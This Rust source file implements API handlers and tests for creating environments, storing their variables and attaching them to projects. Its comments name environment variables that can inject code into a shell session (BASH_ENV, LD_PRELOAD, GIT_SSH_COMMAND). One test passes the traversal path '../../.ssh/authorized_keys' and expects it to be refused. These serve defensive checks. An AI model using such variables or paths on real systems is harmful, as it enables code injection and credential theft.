//! Environments: what a session starts *with*.
//!
//! The HTTP surface over [`crate::environments`], which is where the rules
//! are. Nothing here decides who may do what — every read pastes
//! `filed_where` through that module, so an environment somebody holds no
//! grant on is **absent rather than refused**, and every write goes through a
//! method that asks for `Admin` itself. A handler that checked a level of its
//! own would be a second answer able to disagree with the first.
//!
//! **Reads name the read method and writes name the write one.** `one` passes
//! at `Viewer`; `change`, `set_repos`, `delete`, `select` and the two variable
//! routes pass at `Admin`. That split is the second of the five mistakes in
//! `docs/paths-and-ownership.md`, and here it is not only about disclosure:
//! everything writable on an environment runs in somebody else's session, so
//! `Admin` is the level the module is written at and the level this surface
//! has to ask for.
//!
//! ## Names, never values
//!
//! An environment's variables are vault rows at
//! [`crate::environments::env_scope`], and this module writes them and lists
//! their **names**. No route here returns a value. The one route in the
//! product that hands a stored value back is `api::secrets::reveal_secret`,
//! which writes to the access log before it answers, and that is what makes it
//! defensible at all.
//!
//! ## Filing one is not a route here
//!
//! It is a transfer, and `PUT /api/v1/directories/{id}/items` is the one place
//! a thing changes hands — an environment names itself there as
//! `FiledKind::Environment` like every other kind. What filing one does is
//! take its variables with it, re-sealed against the directory;
//! `Access::transfer_in` is where that is written, once. Filing one asks for
//! **admin** on the destination, which is `FiledKind::filing_level` and is the
//! same level `Environments::create` asks for when one is born in a directory.
//!
//! Creating one *in* a directory is here, because an environment is born at a
//! root rather than made and then moved: its path is its identity and names
//! are unique per root.
//!
//! ## Pointing a project at one
//!
//! `PUT` and `DELETE` on `/api/v1/projects/{id}/environment`, tagged
//! `environments` and handled here — the same way `api::skills` owns
//! `/api/v1/sessions/{id}/skills`. The rule they carry is D3: a project may
//! only point at an environment under its own permission root, enforced in
//! `Environments::select` and not restated here.

use super::access::{acting_in, whoever};
use super::{Acting, ApiError, ApiResult, ErrorCode};
use crate::access::FiledKind;
use crate::auth::Principal;
use crate::environments::{
    env_scope_of, Environment, EnvironmentEdit, NewEnvironment, Refused, Root,
};
use crate::projects::Project;
// **The repositories screen's type, not a second one of the same shape.**
// utoipa registers a schema by its short name, so a second `EnvVariable` would
// silently become whichever of the two the generator reached last — the hazard
// `api::access::FiledRef` is named for. One name and one value on the wire is
// one type.
use super::repos::EnvVariable;
use crate::vault::Key;
use crate::AppState;
use axum::{extract::Path, http::StatusCode, Extension, Json};
use serde::Deserialize;
use utoipa::ToSchema;

// ── the sentences ───────────────────────────────────────────────────────
//
// Together rather than inline at the four call sites, so the copy can be read
// and replaced as a set. The rest of what this surface says comes back from
// `crate::environments` as a [`Refused`], which is where those sentences are
// written for the same reason.

/// A variable arriving with nothing in it.
///
/// The sentence `api::secrets` gives for the same mistake, in this screen's
/// noun: a write with an empty value looks like a removal somebody typed in
/// the wrong place, and doing it quietly would leave the old value standing.
const EMPTY_VALUE: &str = "paste the value, or remove this variable instead";

/// A set with nothing usable in it. `api::repos`' sentence for the same
/// answer.
const NOTHING_TO_STORE: &str = "nothing to store";

/// A refusal somebody can act on, rather than a 500 with a backtrace in it.
///
/// The sentences come from `environments.rs` and are what the form puts under
/// the field, so they are written there, together, rather than assembled here.
/// The same shape `api::projects::wrote` has, over this module's own
/// [`Refused`] — two types rather than one because the two modules' rules are
/// their own.
fn wrote(e: anyhow::Error) -> ApiError {
    match e.downcast::<Refused>() {
        Ok(no) => ApiError::new(ErrorCode::InvalidRequest, no.to_string()),
        Err(e) => e.into(),
    }
}

/// The repositories an environment brings, in the order they are checked out.
///
/// A whole list rather than add-and-remove, because the order is part of the
/// answer — the first checkout is the one the agent starts in — and two routes
/// that each move one entry cannot express a reorder without a third.
#[derive(Debug, Deserialize, ToSchema)]
#[serde(rename_all = "camelCase")]
pub struct EnvironmentRepos {
    pub repos: Vec<ft_core::RepoId>,
}

/// A variable's value, on its way in.
///
/// Write-only. There is no route here that reads one back, and the field is
/// deliberately not on [`Environment`] — see the module header.
#[derive(Debug, Deserialize, ToSchema)]
#[serde(rename_all = "camelCase")]
pub struct NewVariable {
    /// What to store from now on. The previous value is not recoverable.
    pub value: String,
}

/// A set of variables to hold, typed one at a time or pasted as a whole
/// `.env`.
///
/// **The same route for both, because they are the same thing arriving in two
/// shapes** — `api::repos::NewEnv`'s shape, and the file is the shape people
/// already have. The pasted text is parsed by `ft_core::dotenv::parse` on this
/// side rather than in a browser: quoting is where this goes wrong, and there
/// should be one implementation of it.
///
/// **Additive.** A name not mentioned is left alone, so a paste adds to what is
/// there rather than replacing the set. Removing one is
/// [`remove_environment_variable`], by name, which is the act somebody means
/// when they mean it.
#[derive(Debug, Deserialize, ToSchema)]
#[serde(rename_all = "camelCase")]
pub struct EnvironmentVariables {
    /// Typed, one name and one value at a time.
    #[serde(default)]
    pub variables: Vec<EnvVariable>,
    /// A pasted `.env`, as text.
    #[serde(default)]
    pub dotenv: Option<String>,
}

/// Which environment a project should start with.
#[derive(Debug, Deserialize, ToSchema)]
#[serde(rename_all = "camelCase")]
pub struct ChosenEnvironment {
    pub environment_id: ft_core::EnvironmentId,
}

// ── reading ─────────────────────────────────────────────────────────────

/// Every environment this person can see.
#[utoipa::path(
    get, path = "/api/v1/environments", tag = "environments",
    responses((status = 200, body = Vec<Environment>), (status = 401, body = ApiError)),
)]
pub(super) async fn list_environments(
    Acting(state): Acting<AppState>,
    Extension(principal): Extension<Principal>,
) -> ApiResult<Json<Vec<Environment>>> {
    let me = whoever(&principal)?;
    let mut environments = state.environments.visible(me.id.as_str()).await?;
    name_the_variables(&state, &principal, &mut environments).await?;
    Ok(Json(environments))
}

#[utoipa::path(
    get, path = "/api/v1/environments/{id}", tag = "environments",
    params(("id" = String, Path, description = "Environment id")),
    responses((status = 200, body = Environment), (status = 404, body = ApiError)),
)]
pub(super) async fn one_environment(
    Acting(state): Acting<AppState>,
    Extension(principal): Extension<Principal>,
    Path(id): Path<String>,
) -> ApiResult<Json<Environment>> {
    let me = whoever(&principal)?;
    let mut found = state
        .environments
        .one(me.id.as_str(), &id)
        .await?
        .ok_or_else(|| ApiError::not_found("environment"))?;
    name_the_variables(&state, &principal, std::slice::from_mut(&mut found)).await?;
    Ok(Json(found))
}

/// Fill in the names of the variables each of these holds.
///
/// **One read of the vault for the whole list**, rather than one per
/// environment, which is the shape `api::repos::list_repos` uses for the same
/// question. Nothing is decrypted: a screen that says what a session will
/// bring has no business opening any of them.
///
/// **By scope**, which is what makes a row one of this environment's
/// variables. Who the row is sealed against is decided where it is written —
/// `set_environment_variable` writes the holder — and re-decided where it
/// changes hands, in `Access::transfer_in`. Saying it a third time here would
/// be a third place able to disagree with the other two.
async fn name_the_variables(
    state: &AppState,
    principal: &Principal,
    environments: &mut [Environment],
) -> ApiResult<()> {
    if environments.is_empty() {
        return Ok(());
    }
    let held = state.vault.names_in(acting_in(principal)?).await?;
    for environment in environments.iter_mut() {
        let scope = env_scope_of(environment.id.as_str());
        environment.variables = held
            .iter()
            .filter(|held| held.scope == scope)
            .map(|held| held.name.clone())
            .collect();
    }
    Ok(())
}

// ── writing ─────────────────────────────────────────────────────────────

/// A new environment, in the asker's own space or in a directory they name.
///
/// **Admin on the destination, not writer, and this handler does not check
/// it.** `Environments::create` asks, because everything an environment holds
/// runs in somebody else's session and "the handler checks" is a rule that
/// holds until the second handler. What is resolved here is the directory's
/// slug and name: a slug is what appears in a path and what the name index is
/// unique per, and the name is for the refusal.
#[utoipa::path(
    post, path = "/api/v1/environments", tag = "environments",
    request_body = NewEnvironment,
    responses((status = 201, body = Environment), (status = 400, body = ApiError), (status = 404, body = ApiError)),
)]
pub(super) async fn create_environment(
    Acting(state): Acting<AppState>,
    Extension(principal): Extension<Principal>,
    Json(new): Json<NewEnvironment>,
) -> ApiResult<(StatusCode, Json<Environment>)> {
    let me = whoever(&principal)?;
    let where_ = match &new.directory_id {
        None => Root::Personal(me.slug.clone()),
        Some(directory) => {
            let target = state
                .access
                .directory(directory.as_str())
                .await?
                .ok_or_else(|| ApiError::not_found("directory"))?;
            Root::Directory {
                slug: target.slug,
                name: target.name,
            }
        }
    };
    let id = state
        .environments
        .create(acting_in(&principal)?, me.id.as_str(), &where_, &new)
        .await
        .map_err(wrote)?;
    let made = state
        .environments
        .one(me.id.as_str(), id.as_str())
        .await?
        .ok_or_else(|| ApiError::not_found("environment"))?;
    tracing::info!(by = %me.username, environment = %made.name, path = %made.path, "environment created");
    Ok((StatusCode::CREATED, Json(made)))
}

/// Rename an environment, or change what it does before the agent starts.
///
/// **The path does not follow the name.** `…/acme_ci` is what the environment
/// is found at and it outlives every rename, exactly as a project's does.
///
/// **Absent means cleared.** The setup script and the file are rewritten from
/// what arrives, so a caller keeping one sends it back — `Environments::change`
/// carries the argument, which is that a script somebody believes they removed
/// is a shell command still running in a colleague's session.
#[utoipa::path(
    patch, path = "/api/v1/environments/{id}", tag = "environments",
    params(("id" = String, Path, description = "Environment id")),
    request_body = EnvironmentEdit,
    responses((status = 200, body = Environment), (status = 400, body = ApiError), (status = 404, body = ApiError)),
)]
pub(super) async fn change_environment(
    Acting(state): Acting<AppState>,
    Extension(principal): Extension<Principal>,
    Path(id): Path<String>,
    Json(edit): Json<EnvironmentEdit>,
) -> ApiResult<Json<Environment>> {
    let me = whoever(&principal)?;
    // Absent rather than refused when they may not change it, for the reason
    // every other read gives: an environment you cannot reach is one you are
    // not told exists.
    if !state
        .environments
        .change(me.id.as_str(), &me.slug, &id, &edit)
        .await
        .map_err(wrote)?
    {
        return Err(ApiError::not_found("environment"));
    }
    one_environment(Acting(state), Extension(principal), Path(id)).await
}

/// Replace the repositories an environment brings, in order.
#[utoipa::path(
    put, path = "/api/v1/environments/{id}/repos", tag = "environments",
    params(("id" = String, Path, description = "Environment id")),
    request_body = EnvironmentRepos,
    responses((status = 200, body = Environment), (status = 400, body = ApiError), (status = 404, body = ApiError)),
)]
pub(super) async fn set_environment_repos(
    Acting(state): Acting<AppState>,
    Extension(principal): Extension<Principal>,
    Path(id): Path<String>,
    Json(req): Json<EnvironmentRepos>,
) -> ApiResult<Json<Environment>> {
    let me = whoever(&principal)?;
    if !state
        .environments
        .set_repos(me.id.as_str(), &id, &req.repos)
        .await
        .map_err(wrote)?
    {
        return Err(ApiError::not_found("environment"));
    }
    one_environment(Acting(state), Extension(principal), Path(id)).await
}

/// Remove an environment. The projects pointing at it are released.
///
/// No emptiness check, and that is deliberate: `projects.environment_id` is
/// `on delete set null`, so the database releases them itself and no code path
/// can forget to. Their next session starts the way it did before the
/// environment existed. The variables go with it — they have no foreign key to
/// cascade from, so `Environments::delete` forgets them by scope.
#[utoipa::path(
    delete, path = "/api/v1/environments/{id}", tag = "environments",
    params(("id" = String, Path, description = "Environment id")),
    responses((status = 204), (status = 404, body = ApiError)),
)]
pub(super) async fn delete_environment(
    Acting(state): Acting<AppState>,
    Extension(principal): Extension<Principal>,
    Path(id): Path<String>,
) -> ApiResult<StatusCode> {
    let me = whoever(&principal)?;
    if !state
        .environments
        .delete(&state.vault, me.id.as_str(), &id)
        .await?
    {
        return Err(ApiError::not_found("environment"));
    }
    tracing::info!(by = %me.username, environment = %id, "environment removed, its projects released");
    Ok(StatusCode::NO_CONTENT)
}

// ── the variables ───────────────────────────────────────────────────────

/// Hold a variable for this environment, under this name.
///
/// **A name is the same kind of thing as a grant here**, which is why this is
/// `Admin` and not `Writer`. The worker runs setup under `sh -lc` and
/// `ft_core::dotenv::check` validates a name for syntax only, with no denylist
/// anywhere: `BASH_ENV`, `LD_PRELOAD` and `GIT_SSH_COMMAND` each run somebody's
/// code in a colleague's session with no setup script involved at all. The
/// header of `crate::environments` has the whole argument.
///
/// A `PUT` because the path is the whole identity: the environment and the name
/// say which variable, and sending the same value twice leaves one of it.
#[utoipa::path(
    put, path = "/api/v1/environments/{id}/variables/{name}", tag = "environments",
    params(
        ("id" = String, Path, description = "Environment id"),
        ("name" = String, Path, description = "Variable name"),
    ),
    request_body = NewVariable,
    responses((status = 204), (status = 400, body = ApiError), (status = 404, body = ApiError)),
)]
pub(super) async fn set_environment_variable(
    Acting(state): Acting<AppState>,
    Extension(principal): Extension<Principal>,
    Path((id, name)): Path<(String, String)>,
    Json(req): Json<NewVariable>,
) -> ApiResult<StatusCode> {
    let me = whoever(&principal)?;
    let name = name.trim().to_string();
    // A name a shell would accept, because the alternative is a variable that
    // is stored, listed, and silently absent from every session.
    ft_core::dotenv::check(&name).map_err(|why| ApiError::new(ErrorCode::InvalidRequest, why))?;
    if req.value.trim().is_empty() {
        return Err(ApiError::new(ErrorCode::InvalidRequest, EMPTY_VALUE));
    }

    let environment = administered(&state, me.id.as_str(), &id).await?;
    let holder = sealed_against(&state, &id).await?;
    state
        .vault
        .put(
            Key::of(acting_in(&principal)?, &env_scope_of(&id), &name, &holder),
            // Stored as it arrived. A value is not a name: trimming one would
            // change what a session is given, and whitespace inside a token is
            // not this route's to decide about.
            &req.value,
            &format!("set on the environment {}", environment.name),
        )
        .await?;
    tracing::info!(by = %me.username, environment = %environment.name, variable = %name, "environment variable set");
    Ok(StatusCode::NO_CONTENT)
}

/// Hold a set of variables for this environment, typed or pasted.
///
/// **`Admin`, and the holder, exactly as the single-variable route has them.**
/// A bulk route is a new door into the same room: it goes through
/// [`administered`] and [`sealed_against`] rather than restating either, so
/// there is one answer to who may write a variable name and one answer to who
/// it is sealed against.
///
/// **One transaction, so a paste is all or nothing.** Sixteen requests leave
/// whatever landed when the seventh fails, and a half-applied `.env` is a
/// session that starts with a configuration nobody wrote.
/// [`crate::vault::Vault::put_all`] is the one write.
///
/// **A name this refuses stops the whole set, and the answer says which.**
/// That is the deliberate difference from `api::repos::put_repo_env`, which
/// skips a bad line and reports it: there, a partial store is the ordinary
/// outcome of pasting a file with a stray line in it. Here all-or-nothing is
/// the point, and `ft_core::dotenv::check` is about to carry a denylist of
/// names that change how a shell starts — a name refused for *that* reason
/// must not be quietly dropped out of a set that otherwise succeeded. Both
/// routes read the same `check`, through `parse` for the pasted half, so
/// neither can disagree with it about which names are allowed.
#[utoipa::path(
    put, path = "/api/v1/environments/{id}/variables", tag = "environments",
    params(("id" = String, Path, description = "Environment id")),
    request_body = EnvironmentVariables,
    responses((status = 200, body = Environment), (status = 400, body = ApiError), (status = 404, body = ApiError)),
)]
pub(super) async fn set_environment_variables(
    Acting(state): Acting<AppState>,
    Extension(principal): Extension<Principal>,
    Path(id): Path<String>,
    Json(req): Json<EnvironmentVariables>,
) -> ApiResult<Json<Environment>> {
    let me = whoever(&principal)?;
    let environment = administered(&state, me.id.as_str(), &id).await?;

    let mut keeping: Vec<ft_core::dotenv::Variable> = Vec::new();
    let mut refused: Vec<String> = Vec::new();

    for typed in &req.variables {
        let name = typed.name.trim().to_string();
        match ft_core::dotenv::check(&name) {
            Ok(()) => keeping.push(ft_core::dotenv::Variable {
                name,
                // As it arrived. See the single-variable route.
                value: typed.value.clone(),
            }),
            Err(reason) => refused.push(reason),
        }
    }

    if let Some(text) = req.dotenv.as_deref() {
        let parsed = ft_core::dotenv::parse(text);
        keeping.extend(parsed.variables);
        // The line, because a paste of twenty is read by somebody looking for
        // which one of them this is about.
        refused.extend(
            parsed
                .rejected
                .into_iter()
                .map(|r| format!("line {}: {}", r.line, r.reason)),
        );
    }

    if !refused.is_empty() {
        return Err(ApiError::new(ErrorCode::InvalidRequest, refused.join("; ")));
    }
    if keeping.is_empty() {
        return Err(ApiError::new(ErrorCode::InvalidRequest, NOTHING_TO_STORE));
    }

    // Later wins, across the two halves as well as within the pasted one —
    // `parse` settles it for the text and this settles it for the whole
    // request, so one name is one write and the answer does not depend on
    // which field it arrived in.
    let mut settled: Vec<ft_core::dotenv::Variable> = Vec::with_capacity(keeping.len());
    for variable in keeping {
        match settled.iter_mut().find(|v| v.name == variable.name) {
            Some(existing) => existing.value = variable.value,
            None => settled.push(variable),
        }
    }

    let holder = sealed_against(&state, &id).await?;
    let values: Vec<(&str, &str)> = settled
        .iter()
        .map(|v| (v.name.as_str(), v.value.as_str()))
        .collect();
    state
        .vault
        .put_all(
            acting_in(&principal)?,
            &env_scope_of(&id),
            &holder,
            &values,
            &format!("set on the environment {}", environment.name),
        )
        .await?;
    tracing::info!(
        by = %me.username, environment = %environment.name,
        variables = values.len(), "environment variables set",
    );

    one_environment(Acting(state), Extension(principal), Path(id)).await
}

/// Stop holding a variable for this environment.
///
/// Absent is success — the wanted state is "not there" — so this answers 204
/// whether or not there was one, exactly as `Vault::forget` does. What it does
/// not do is answer that for an environment they may not administer: that is a
/// 404 before anything is read.
#[utoipa::path(
    delete, path = "/api/v1/environments/{id}/variables/{name}", tag = "environments",
    params(
        ("id" = String, Path, description = "Environment id"),
        ("name" = String, Path, description = "Variable name"),
    ),
    responses((status = 204), (status = 404, body = ApiError)),
)]
pub(super) async fn remove_environment_variable(
    Acting(state): Acting<AppState>,
    Extension(principal): Extension<Principal>,
    Path((id, name)): Path<(String, String)>,
) -> ApiResult<StatusCode> {
    let me = whoever(&principal)?;
    // Trimmed on the way out as it was on the way in, so the two routes
    // address the same row.
    let name = name.trim().to_string();
    let environment = administered(&state, me.id.as_str(), &id).await?;
    let holder = sealed_against(&state, &id).await?;
    state
        .vault
        .forget(
            Key::of(acting_in(&principal)?, &env_scope_of(&id), &name, &holder),
            &format!("removed from the environment {}", environment.name),
        )
        .await?;
    tracing::info!(by = %me.username, environment = %environment.name, variable = %name, "environment variable removed");
    Ok(StatusCode::NO_CONTENT)
}

/// This environment, if they may change what runs in it. **`Admin`.**
///
/// `one_to_change` rather than `one`, so a route about to write a variable
/// name cannot pass the read — the second of the five mistakes in
/// `docs/paths-and-ownership.md` is a mutation that went through one. Absent
/// rather than refused, like every other read here.
async fn administered(state: &AppState, person: &str, id: &str) -> ApiResult<Environment> {
    state
        .environments
        .one_to_change(person, id)
        .await?
        .ok_or_else(|| ApiError::not_found("environment"))
}

/// Who this environment's variables are sealed against.
///
/// The person whose root it is, or the directory it is filed in — never
/// whoever is asking. **That is the whole of why a move can find them again:**
/// `Access::transfer_in` re-seals the rows owned by the root an environment is
/// leaving, so a row written under any other owner is one no move would carry
/// and no holder would inherit. `Access::holder_of` is the one place that
/// question is answered, and both ends of a move ask it.
async fn sealed_against(state: &AppState, id: &str) -> ApiResult<String> {
    let at = state
        .access
        .path_of(FiledKind::Environment, id)
        .await?
        .ok_or_else(|| ApiError::not_found("environment"))?;
    Ok(state.access.holder_of(&at).await?)
}

// ── what a project starts with ──────────────────────────────────────────

/// Point a project at an environment.
///
/// **`Admin` on the project**, and D3 — a project may only point at an
/// environment under its own permission root. Both are `Environments::select`,
/// which is also where the sentence naming the two roots comes from.
#[utoipa::path(
    put, path = "/api/v1/projects/{id}/environment", tag = "environments",
    params(("id" = String, Path, description = "Project id")),
    request_body = ChosenEnvironment,
    responses((status = 200, body = Project), (status = 400, body = ApiError), (status = 404, body = ApiError)),
)]
pub(super) async fn select_environment(
    Acting(state): Acting<AppState>,
    Extension(principal): Extension<Principal>,
    Path(id): Path<String>,
    Json(req): Json<ChosenEnvironment>,
) -> ApiResult<Json<Project>> {
    let me = whoever(&principal)?;
    if !state
        .environments
        .select(me.id.as_str(), &id, req.environment_id.as_str())
        .await
        .map_err(wrote)?
    {
        return Err(ApiError::not_found("project"));
    }
    tracing::info!(by = %me.username, project = %id, environment = %req.environment_id, "project points at an environment");
    state
        .projects
        .one(me.id.as_str(), &id)
        .await?
        .map(Json)
        .ok_or_else(|| ApiError::not_found("project"))
}

/// Take a project back to starting with nothing.
///
/// **Nothing is asked of the environment.** Stopping using something is not an
/// act on it, and somebody who administers a project can always get it out of a
/// configuration they cannot read.
#[utoipa::path(
    delete, path = "/api/v1/projects/{id}/environment", tag = "environments",
    params(("id" = String, Path, description = "Project id")),
    responses((status = 204), (status = 404, body = ApiError)),
)]
pub(super) async fn deselect_environment(
    Acting(state): Acting<AppState>,
    Extension(principal): Extension<Principal>,
    Path(id): Path<String>,
) -> ApiResult<StatusCode> {
    let me = whoever(&principal)?;
    if !state.environments.deselect(me.id.as_str(), &id).await? {
        return Err(ApiError::not_found("project"));
    }
    tracing::info!(by = %me.username, project = %id, "project starts with nothing again");
    Ok(StatusCode::NO_CONTENT)
}

#[cfg(test)]
mod tests {
    use super::*;
    // `FiledKind` arrives through the glob: the module above imports it for
    // `sealed_against`.
    use crate::access::{Level, NewGrant, SubjectKind};
    use crate::environments::NewEnvironment;
    use std::sync::Arc;

    /// A database with an organisation and an administrator, and the state to
    /// call a handler with. The arrangement `api/projects.rs` uses, because an
    /// environment needs exactly what a project does plus the vault.
    async fn fixture() -> (AppState, Principal) {
        let (db, _admin) = crate::db::Db::open_for_test_owned().await.unwrap();
        let accounts = crate::accounts::Accounts::new(db.pool().clone());
        let user = accounts
            .user_by_name(&accounts.org().await.unwrap(), "admin")
            .await
            .unwrap()
            .unwrap();
        let principal = Principal {
            subject: "admin".into(),
            via: crate::auth::Via::Session,
            user: Some(user),
            org: Some(accounts.org().await.unwrap()),
        };
        let vault = Arc::new(crate::vault::Vault::new(
            db.pool().clone(),
            crate::vault::crypto::RootKey::generate(),
        ));
        // The installation's own organisation, through `Db`'s `org::Home` — the
        // one resolution path — because the signing key is derived for one.
        let org = db.scoped().await.unwrap().org().clone();
        let names = crate::preview::Names::from_vault(&vault, &org);
        let connections = crate::providers::Connections::opened(db.pool().clone())
            .await
            .unwrap();
        let fleet = crate::fleet::Fleet::new(db.clone());
        (
            AppState {
                paywall: Default::default(),
                seats: Default::default(),
                // Off, which is every deployment that has not set the variable.
                provisioning: Default::default(),
                billing: Default::default(),
                invitations: crate::invitations::Invitations::new(db.pool().clone()),
                skills: crate::skills::Skills::new(db.pool().clone()),
                roles: crate::roles::Roles::new(db.pool().clone()),
                agent_teams: crate::agent_teams::AgentTeams::new(db.pool().clone()),
                projects: crate::projects::Projects::new(db.pool().clone()),
                environments: crate::environments::Environments::new(db.pool().clone()),
                limits: crate::limits::Limits::new(db.pool().clone()),
                updates: crate::updates::Updates::new(db.pool().clone()),
                policy: crate::auth::Policy::open(),
                // Not read: these fixtures stand up components rather than a
                // door. The default row is what every installation has, so a
                // fixture that reached the database for it would be asserting
                // about a value it did not set.
                sign_in: crate::auth::SignIn::new(crate::auth::Policy::open(), db.pool().clone()),
                access: crate::access::Access::new(db.pool().clone()),
                connections,
                db,
                accounts,
                fleet,
                vault,
                names,
                key_source: "test".into(),
                home: std::env::temp_dir(),
                pending: Default::default(),
                renewals: Default::default(),
                forwards: Default::default(),
                previews: Default::default(),
                mail: Default::default(),
                public_url: "http://localhost:3000".into(),
                api_url: "http://localhost:4400".into(),
                machines: None,
                selling: None,
                google: None,
            },
            principal,
        )
    }

    /// Somebody who is not an administrator, and the principal to ask as them.
    async fn colleague(state: &AppState, name: &str) -> Principal {
        let org = crate::org::Org::resolved(state.db.org().await.unwrap());
        let (user, _) = state
            .accounts
            .create_user(
                &org,
                name,
                &format!("{name}@example.test"),
                "member",
                crate::billing::seats::Allowance::Unlimited,
            )
            .await
            .unwrap();
        Principal {
            subject: name.into(),
            via: crate::auth::Via::Session,
            user: Some(user),
            org: Some(crate::org::Org::resolved(org.as_str())),
        }
    }

    /// A directory this person administers.
    async fn a_directory(state: &AppState, who: &Principal, name: &str) -> String {
        let org = crate::org::Org::resolved(state.db.org().await.unwrap());
        let made = state
            .access
            .create_directory(
                &org,
                name,
                &who.user.as_ref().unwrap().id,
                &[NewGrant {
                    subject_kind: SubjectKind::Person,
                    subject_id: who.user.as_ref().unwrap().id.as_str().into(),
                    level: Level::Admin,
                }],
            )
            .await
            .unwrap();
        made.id.as_str().to_string()
    }

    async fn granted(
        state: &AppState,
        directory: &str,
        by: &Principal,
        who: &Principal,
        at: Level,
    ) {
        state
            .access
            .set_grant(
                directory,
                SubjectKind::Person,
                who.user.as_ref().unwrap().id.as_str(),
                at,
                &by.user.as_ref().unwrap().id,
            )
            .await
            .unwrap();
    }

    fn asked_for(name: &str) -> NewEnvironment {
        NewEnvironment {
            name: name.into(),
            description: None,
            directory_id: None,
        }
    }

    /// A variable name two tests here use **incidentally**, checked against
    /// the list that would stop it being usable.
    ///
    /// Neither of those tests is about `ft_core::dotenv`'s denylist. One is
    /// about which *route* may bring a name into `environment:<id>`, and its
    /// second half needs the environment's own route to accept a name; the
    /// other is about the *level* a writer is refused at, and `check` runs
    /// before the grant is read, so a refused name is answered by the list
    /// instead of by the authorization under test. A name on that list
    /// therefore does not weaken either test — it replaces the question each
    /// one asks.
    ///
    /// **This is why `main` went red.** The branch that wrote these two tests
    /// named `BASH_ENV`, the branch that added the denylist refused exactly
    /// that name, and each was green where it was written. The premise is
    /// asserted here rather than left implicit, so the next entry on that list
    /// fails with a sentence saying what to do about it instead of an `unwrap`
    /// a hundred lines down.
    ///
    /// A credential name is a deliberate choice of category: the list is about
    /// names that change how a shell or a program *starts* — what it sources,
    /// what it loads, what it is told to run — and what a key opens is not one
    /// of those. The tests that *are* about the list name their own.
    fn an_incidental_name() -> &'static str {
        const NAME: &str = "STRIPE_KEY";
        assert!(
            ft_core::dotenv::check(NAME).is_ok(),
            "`{NAME}` is on `ft_core::dotenv`'s refused list now, so it cannot be the \
             incidental name here. Pick another ordinary one rather than changing what \
             these tests assert — neither of them is about that list."
        );
        NAME
    }

    async fn made(state: &AppState, who: &Principal, name: &str) -> Environment {
        let (status, Json(one)) = create_environment(
            Acting(state.clone()),
            Extension(who.clone()),
            Json(asked_for(name)),
        )
        .await
        .unwrap();
        assert_eq!(status, StatusCode::CREATED);
        one
    }

    async fn a_project(state: &AppState, who: &Principal, name: &str) -> Project {
        let (_, Json(one)) = crate::api::projects::create_project(
            Acting(state.clone()),
            Extension(who.clone()),
            Json(crate::projects::NewProject {
                name: name.into(),
                description: None,
                directory_id: None,
                environment_id: None,
            }),
        )
        .await
        .unwrap();
        one
    }

    async fn a_repo(state: &AppState, who: &Principal, slug: &str) -> ft_core::RepoId {
        state
            .db
            .ensure_repo(
                slug,
                &format!("git@github.com:{slug}.git"),
                None,
                None,
                who.user.as_ref().unwrap().id.as_str(),
                None,
            )
            .await
            .unwrap()
            .id
    }

    fn why(e: &ApiError) -> String {
        e.message.clone()
    }

    // ── the whole line, through the handlers ────────────────────────────

    /// Made, read, renamed, removed — and the path does not follow the name.
    #[tokio::test]
    async fn an_environment_is_made_read_renamed_and_removed_and_the_path_does_not_move() {
        let (state, me) = fixture().await;

        let one = made(&state, &me, "Acme CI").await;
        assert_eq!(one.path, "u/admin/acme_ci");
        assert_eq!(one.projects, 0, "an empty environment is an ordinary one");
        assert!(one.may_administer, "it is theirs");
        assert!(one.repos.is_empty());
        assert!(one.variables.is_empty());
        assert_eq!(one.setup, None);

        let Json(seen) = one_environment(
            Acting(state.clone()),
            Extension(me.clone()),
            Path(one.id.as_str().to_string()),
        )
        .await
        .unwrap();
        assert_eq!(seen.id, one.id);

        let Json(renamed) = change_environment(
            Acting(state.clone()),
            Extension(me.clone()),
            Path(one.id.as_str().to_string()),
            Json(EnvironmentEdit {
                name: "Acme staging".into(),
                description: Some("what CI runs".into()),
                setup: Some("make deps".into()),
                env_file: Some(".env".into()),
            }),
        )
        .await
        .unwrap();
        assert_eq!(renamed.name, "Acme staging");
        assert_eq!(renamed.setup.as_deref(), Some("make deps"));
        assert_eq!(renamed.env_file.as_deref(), Some(".env"));
        assert_eq!(
            renamed.path, "u/admin/acme_ci",
            "the path is an identity and a rename is not a move",
        );

        assert_eq!(
            delete_environment(
                Acting(state.clone()),
                Extension(me.clone()),
                Path(one.id.as_str().to_string()),
            )
            .await
            .unwrap(),
            StatusCode::NO_CONTENT,
        );
        assert_eq!(
            one_environment(
                Acting(state.clone()),
                Extension(me.clone()),
                Path(one.id.as_str().to_string()),
            )
            .await
            .unwrap_err()
            .code,
            ErrorCode::NotFound,
        );
    }

    /// A path out of the workspace is not a path in it, and a name is checked
    /// where it is typed.
    #[tokio::test]
    async fn an_edit_is_refused_in_words_the_form_can_show() {
        let (state, me) = fixture().await;
        let one = made(&state, &me, "Acme CI").await;

        let no = change_environment(
            Acting(state.clone()),
            Extension(me.clone()),
            Path(one.id.as_str().to_string()),
            Json(EnvironmentEdit {
                name: "Acme CI".into(),
                description: None,
                setup: None,
                env_file: Some("../../.ssh/authorized_keys".into()),
            }),
        )
        .await
        .unwrap_err();
        assert_eq!(no.code, ErrorCode::InvalidRequest);
        assert!(why(&no).contains("inside the workspace"), "{}", why(&no));

        let no = change_environment(
            Acting(state.clone()),
            Extension(me.clone()),
            Path(one.id.as_str().to_string()),
            Json(EnvironmentEdit {
                name: "   ".into(),
                description: None,
                setup: None,
                env_file: None,
            }),
        )
        .await
        .unwrap_err();
        assert_eq!(no.code, ErrorCode::InvalidRequest);
        assert!(why(&no).contains("needs a name"), "{}", why(&no));
    }

    /// The list holds what the asker can reach and nothing else, and one they
    /// cannot reach is **absent rather than refused** — a 403 would confirm it
    /// exists.
    #[tokio::test]
    async fn the_list_holds_only_what_the_asker_can_reach() {
        let (state, me) = fixture().await;
        let ana = colleague(&state, "ana").await;
        let mine = made(&state, &me, "Acme CI").await;

        let Json(ours) = list_environments(Acting(state.clone()), Extension(me.clone()))
            .await
            .unwrap();
        assert_eq!(ours.len(), 1);
        assert_eq!(ours[0].id, mine.id);

        let Json(hers) = list_environments(Acting(state.clone()), Extension(ana.clone()))
            .await
            .unwrap();
        assert!(hers.is_empty(), "nothing of mine is on her list");

        assert_eq!(
            one_environment(
                Acting(state.clone()),
                Extension(ana.clone()),
                Path(mine.id.as_str().to_string()),
            )
            .await
            .unwrap_err()
            .code,
            ErrorCode::NotFound,
            "absent, not refused",
        );
    }

    // ── the variables ───────────────────────────────────────────────────

    /// **Names, never values**, on both reads.
    ///
    /// The assertion is over the serialized body rather than over the field,
    /// because what this is about is what goes on the wire: a field added
